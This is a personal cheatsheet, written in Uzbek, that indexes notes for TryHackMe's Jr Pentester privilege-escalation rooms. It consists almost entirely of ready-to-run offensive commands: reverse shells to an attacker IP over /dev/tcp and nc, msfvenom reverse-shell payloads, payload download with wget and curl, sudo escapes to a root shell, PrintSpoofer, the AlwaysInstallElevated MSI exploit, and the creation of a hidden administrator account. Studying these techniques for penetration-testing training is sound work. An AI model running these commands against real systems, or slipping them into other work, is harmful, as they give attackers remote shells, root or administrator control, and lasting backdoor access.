# 📚 Privilege Escalation — Mundarija

> **TryHackMe | Jr Pentester | Privilege Escalation bo'limi**
> Barcha roomlar bo'yicha shaxsiy konspekt va cheatsheet to'plami.

---

## 🗂️ Roomlar Ro'yxati

| # | Room | Asosiy Mavzu | Fayl |
|---|------|--------------|------|
| 01 | 🐚 What the Shell? | Reverse/Bind shell, msfvenom, stabilizatsiya | [pe01_what_the_shell.md](pe01_what_the_shell.md) |
| 02 | 🐧 Linux Privilege Escalation | sudo, SUID, cron, PATH, kernel exploit | [pe02_linux_privesc.md](pe02_linux_privesc.md) |
| 03 | 🪟 Windows Privilege Escalation | Token, xizmat, MSI, registry, DLL hijack | [pe03_windows_privesc.md](pe03_windows_privesc.md) |

---

## ⚡ Tezkor Cheatsheet

### 🐚 Shell

```bash
# Tinglovchi:
nc -lvnp 4444
rlwrap nc -lvnp 4444        # Stabilroq

# Linux reverse shell:
bash -i >& /dev/tcp/IP/4444 0>&1
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc IP 4444>/tmp/f

# Shell stabilizatsiya:
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm

# msfvenom payload:
msfvenom -p linux/x86/shell_reverse_tcp LHOST=IP LPORT=4444 -f elf > shell.elf
msfvenom -p windows/shell_reverse_tcp LHOST=IP LPORT=4444 -f exe > shell.exe

# Fayl uzatish:
python3 -m http.server 8000
wget http://IP:8000/file
curl http://IP:8000/file -o file
```

### 🐧 Linux PrivEsc

```bash
# Asosiy tekshiruvlar:
whoami && id
sudo -l                              # Sudo imtiyozlar
find / -perm -4000 -type f 2>/dev/null  # SUID
cat /etc/crontab                    # Cron jobs
uname -r                            # Kernel versiyasi

# LinPEAS:
./linpeas.sh 2>/dev/null | tee out.txt

# GTFOBins dan foydalanish:
# sudo find:
sudo find . -exec /bin/bash \; -quit
# sudo vim:
sudo vim -c ':!/bin/bash'
# sudo python:
sudo python3 -c 'import os; os.system("/bin/bash")'
```

### 🪟 Windows PrivEsc

```cmd
# Asosiy tekshiruvlar:
whoami /priv
whoami /groups
systeminfo

# WinPEAS:
.\winPEAS.exe

# SeImpersonatePrivilege → PrintSpoofer:
.\PrintSpoofer.exe -i -c cmd

# AlwaysInstallElevated:
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
msfvenom -p windows/shell_reverse_tcp LHOST=IP LPORT=4444 -f msi > shell.msi
msiexec /quiet /qn /i shell.msi

# Foydalanuvchi qo'shish:
net user hacker Pass123 /add
net localgroup administrators hacker /add
```

---

## 🧠 Eslab Qolish Uchun

### Linux PrivEsc tekshruv tartibi:
```
1. sudo -l               → Sudo bypass (GTFOBins)
2. find / -perm -4000    → SUID (GTFOBins)
3. cat /etc/crontab      → Cron job script o'zgartirish
4. uname -r              → Kernel exploit (searchsploit)
5. ./linpeas.sh          → Avtomatik topish
```

### Windows PrivEsc tekshruv tartibi:
```
1. whoami /priv          → SeImpersonatePrivilege (Potato)
2. .\winPEAS.exe         → Avtomatik topish
3. AlwaysInstallElevated → MSI exploit
4. accesschk.exe         → Xizmat ruxsati
5. cmdkey /list          → Saqlangan parollar
```

### Muhim saytlar:
| Resurs | URL |
|--------|-----|
| GTFOBins (Linux) | https://gtfobins.github.io |
| LOLBAS (Windows) | https://lolbas-project.github.io |
| RevShells | https://revshells.com |
| LinPEAS/WinPEAS | https://github.com/carlospolop/PEASS-ng |
| HackTricks | https://book.hacktricks.xyz |

---

*Yaratilgan: TryHackMe Jr Pentester — Privilege Escalation bo'limi asosida*
